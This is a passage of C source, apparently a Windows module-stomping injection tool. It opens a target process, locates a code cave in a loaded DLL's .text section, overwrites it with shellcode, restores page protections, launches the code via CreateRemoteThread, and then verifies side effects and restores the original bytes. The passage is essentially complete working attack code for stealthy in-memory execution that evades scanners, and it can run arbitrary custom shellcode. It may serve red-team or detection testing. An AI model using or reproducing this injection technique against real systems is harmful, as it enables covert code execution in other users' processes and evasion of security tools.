    h_proc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                         PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success\n");

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR stale[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(stale, sizeof(stale) / sizeof(stale[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (DeleteFileW(stale)) {
            printf("[*] removed pre-existing temp marker %ls\n", stale);
        }
    }

    /* Parse target host module .text and pick the stomping region. */
    if (!parse_remote_text(h_proc, mod.base, &text)) {
        goto cleanup;
    }
    text_end_rva = text.text_rva + text.text_vsize;
    printf("[+] target .text: rva=0x%llx vsize=0x%llx raw=0x%llx "
           "mapped_end=0x%llx slack=0x%llx entry=0x%llx\n",
           (unsigned long long)text.text_rva,
           (unsigned long long)text.text_vsize,
           (unsigned long long)text.text_raw_size,
           (unsigned long long)text.text_limit_rva,
           (unsigned long long)(text.text_limit_rva > text_end_rva ?
                                text.text_limit_rva - text_end_rva : 0),
           (unsigned long long)text.entry_rva);

    if (has_text_offset) {
        uint64_t off = (uint64_t)text_offset;
        uint64_t limit_off;
        if (text.text_limit_rva <= text.text_rva) {
            fprintf(stderr, "[-] invalid .text mapping range\n");
            goto cleanup;
        }
        limit_off = text.text_limit_rva - text.text_rva;
        if (off > limit_off || (uint64_t)sc_size > limit_off - off) {
            fprintf(stderr, "[-] --text-offset 0x%llx + payload %lu exceeds "
                            "mapped .text size 0x%llx\n",
                    (unsigned long long)off, (unsigned long)sc_size,
                    (unsigned long long)limit_off);
            goto cleanup;
        }
        cave_rva = text.text_rva + off;
        cave_source = (cave_rva >= text_end_rva) ?
                      "--text-offset in trailing alignment slack" :
                      "--text-offset (operator-selected active .text region)";
        if (text.entry_rva >= cave_rva &&
            text.entry_rva < cave_rva + (uint64_t)sc_size) {
            fprintf(stderr, "[-] --text-offset range overlaps the PE entry "
                            "point/ DllMain rva 0x%llx; refusing unsafe patch "
                            "(thread creation sends DLL_THREAD_ATTACH)\n",
                    (unsigned long long)text.entry_rva);
            goto cleanup;
        }
        if (cave_rva < text_end_rva) {
            fprintf(stderr, "[!] warning: --text-offset selects bytes inside "
                            "declared .text code; ensure it is a rarely-used "
                            "safe region\n");
        }
    } else {
        if (!find_safe_text_cave(h_proc, mod.base, &text, sc_size,
                                 &cave_rva, &cave_source)) {
            fprintf(stderr, "[-] host DLL %ls .text has no safe code cave of "
                            "%lu bytes (no trailing slack or padding run); use a "
                            "larger --dll (e.g. winhttp.dll) or --text-offset\n",
                    host_dll, (unsigned long)sc_size);
            goto cleanup;
        }
    }
    cave_addr = mod.base + cave_rva;
    if (cave_rva < text.text_rva ||
        cave_rva + (uint64_t)sc_size > text.text_limit_rva ||
        cave_rva + (uint64_t)sc_size > mod.size) {
        fprintf(stderr, "[-] selected .text cave 0x%llx+%lu is outside module/.text bounds\n",
                (unsigned long long)cave_rva, (unsigned long)sc_size);
        goto cleanup;
    }
    if (!validate_exec_image_range(h_proc, mod.base, cave_addr, sc_size)) {
        fprintf(stderr, "[-] selected .text cave is not executable MEM_IMAGE memory; "
                        "precondition missing\n");
        goto cleanup;
    }
    printf("[+] .text cave @ 0x%llx (rva 0x%llx, %lu bytes, %s)\n",
           (unsigned long long)cave_addr, (unsigned long long)cave_rva,
           (unsigned long)sc_size,
           cave_source ? cave_source : "unknown");

    /* Back up original bytes before modifying anything. */
    backup = (BYTE *)malloc(sc_size);
    if (!backup) {
        fprintf(stderr, "[-] out of memory for .text backup\n");
        goto cleanup;
    }
    if (!read_remote(h_proc, cave_addr, backup, sc_size)) {
        fprintf(stderr, "[-] ReadProcessMemory(.text backup) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    printf("[+] backed up %lu original .text bytes\n", (unsigned long)sc_size);

    /* Overwrite .text: make the page writable (never RWX), write shellcode,
     * then restore the original protection before execution. */
    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)cave_addr, sc_size,
                          PAGE_READWRITE, &original_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(.text -> RW) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    patched = 1;
    if (!write_remote(h_proc, cave_addr, sc, sc_size)) {
        fprintf(stderr, "[-] WriteProcessMemory(.text shellcode) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    {
        DWORD ignored = 0;
        if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)cave_addr, sc_size,
                              original_protect, &ignored)) {
            fprintf(stderr, "[-] VirtualProtectEx(.text restore protection 0x%lx) "
                            "failed (error %lu)\n",
                    (unsigned long)original_protect, GetLastError());
            goto cleanup;
        }
    }
    FlushInstructionCache(h_proc, (LPCVOID)(uintptr_t)cave_addr, sc_size);
    {
        BYTE *check = (BYTE *)malloc(sc_size);
        if (!check) {
            fprintf(stderr, "[-] out of memory for .text write verification\n");
            goto cleanup;
        }
        if (!read_remote(h_proc, cave_addr, check, sc_size) ||
            memcmp(check, sc, sc_size) != 0) {
            free(check);
            fprintf(stderr, "[-] .text shellcode read-back verification failed\n");
            goto cleanup;
        }
        free(check);
    }
    printf("[+] overwrote .text via RW: wrote %lu bytes, protection restored to 0x%lx\n",
           (unsigned long)sc_size, (unsigned long)original_protect);

    /* Execute from the module-backed .text page. */
    h_thread = CreateRemoteThread(h_proc, NULL, 0,
                                  (LPTHREAD_START_ROUTINE)(uintptr_t)cave_addr,
                                  NULL, 0, &tid);
    if (!h_thread) {
        fprintf(stderr, "[-] CreateRemoteThread failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    thread_running = 1;
    printf("[+] CreateRemoteThread: tid=%lu start=0x%llx (inside %ls .text)\n",
           (unsigned long)tid, (unsigned long long)cave_addr,
           wcs_basename(host_dll));
    {
        uint64_t start_addr = 0;
        if (query_thread_start_address(h_thread, &start_addr)) {
            if (start_addr == cave_addr) {
                printf("[+] verified remote thread start 0x%llx is inside "
                       "MEM_IMAGE %ls .text\n",
                       (unsigned long long)start_addr, wcs_basename(host_dll));
            } else {
                fprintf(stderr, "[-] remote thread start address 0x%llx does "
                                "not match .text cave 0x%llx\n",
                        (unsigned long long)start_addr,
                        (unsigned long long)cave_addr);
                start_check_failed = 1;
            }
        } else {
            printf("[*] NtQueryInformationThread start check unavailable; "
                   "thread start argument was validated in MEM_IMAGE .text\n");
        }
    }

    wait_res = WaitForSingleObject(h_thread, timeout_ms);
    if (wait_res == WAIT_TIMEOUT) {
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            thread_running = 0;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited while thread was pending, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            fprintf(stderr, "[-] remote thread did not finish within %lu ms; "
                            "leaving stomped .text bytes in place (thread may still "
                            "be executing)\n", (unsigned long)timeout_ms);
            leave_stomped = 1;
            goto cleanup;
        }
    } else if (wait_res != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] WaitForSingleObject(remote thread) failed "
                        "(result %lu, error %lu); leaving stomped bytes in place\n",
                (unsigned long)wait_res, GetLastError());
        leave_stomped = 1;
        goto cleanup;
    } else {
        thread_running = 0;
        if (GetExitCodeThread(h_thread, &thread_code)) {
            printf("[+] remote thread finished, exit code=0x%lx (%lu)\n",
                   (unsigned long)thread_code, (unsigned long)thread_code);
        }
        if (WaitForSingleObject(h_proc, 200) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running\n");
        }
    }

    /* Restore original .text bytes while the target is alive. Execution has
     * completed (the remote thread exited), so no CPU is executing the
     * overwritten region when the backup bytes are written back. */
    if (!process_exited) {
        if (!restore_text_bytes(h_proc, cave_addr, backup, sc_size,
                                original_protect)) {
            fprintf(stderr, "[-] failed to restore original DLL .text bytes and "
                            "protection\n");
            leave_stomped = 1;
            goto cleanup;
        }
        patched = 0;
        FlushInstructionCache(h_proc, (LPCVOID)(uintptr_t)cave_addr, sc_size);
        printf("[+] restored original .text bytes and protection 0x%lx "
               "(read-back verified)\n",
               (unsigned long)original_protect);
    } else {
        printf("[*] target exited before .text bytes could be restored\n");
        patched = 0; /* process is gone; nothing left to restore */
    }

    /* Verify embedded payload side effects where observable. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n;
        if (process_exited) {
            fprintf(stderr, "[-] target exited unexpectedly during create_temp_file "
                            "payload (exit code=%lu)\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(path, sizeof(path) / sizeof(path[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            wprintf(L"[+] verified temp file created: %ls\n", path);
        } else {
            fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited) {
            if (WaitForSingleObject(h_proc, timeout_ms) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
            }
        }
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "" : "still running (",
                    (unsigned long)process_code);
            if (!process_exited) {
                fprintf(stderr, ")\n");
            }
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else {
        if (process_exited) {
            if (result_check != NULL) {
                fprintf(stderr, "[-] target exited unexpectedly during %s payload "
                                "(exit code=%lu)\n",
                        result_check, (unsigned long)process_code);
                goto cleanup;
            }
            printf("[+] custom shellcode caused target exit (exit code=%lu); "
                   ".text restore was not possible\n",
                   (unsigned long)process_code);
        } else if (result_check == NULL) {
            printf("[+] custom shellcode thread completed and target is alive\n");
        } else {
            printf("[+] payload thread completed and target is alive\n");
        }
    }

    /* Check target stability after restoration. */
    if (!process_exited) {
        Sleep(SETTLE_MS);
        if (WaitForSingleObject(h_proc, 100) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            fprintf(stderr, "[-] target exited unexpectedly during stability check, "
                            "exit code=%lu\n", (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] target process still running and stable\n");
    }

    if (start_check_failed) {
        fprintf(stderr, "[-] remote thread start verification failed\n");
        goto cleanup;
    }

    rc = 0;

cleanup:
    if (patched && !process_exited && h_proc && !thread_running &&
        !leave_stomped && backup) {
        if (restore_text_bytes(h_proc, cave_addr, backup, sc_size,
                               original_protect)) {
            patched = 0;
            printf("[+] restored original DLL .text bytes and protection during "
                   "cleanup\n");
        } else {
            fprintf(stderr, "[-] cleanup could not restore DLL .text bytes\n");
        }
    }
    if (leave_stomped && !process_exited) {
        printf("[*] leaving %lu overwritten .text bytes at 0x%llx in live target\n",
               (unsigned long)sc_size, (unsigned long long)cave_addr);
    }

    if (backup) {
        free(backup);
    }
    if (h_thread) CloseHandle(h_thread);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }
    if (host_dll_owned) {
        free((void *)host_dll);
    }

    return rc;
}
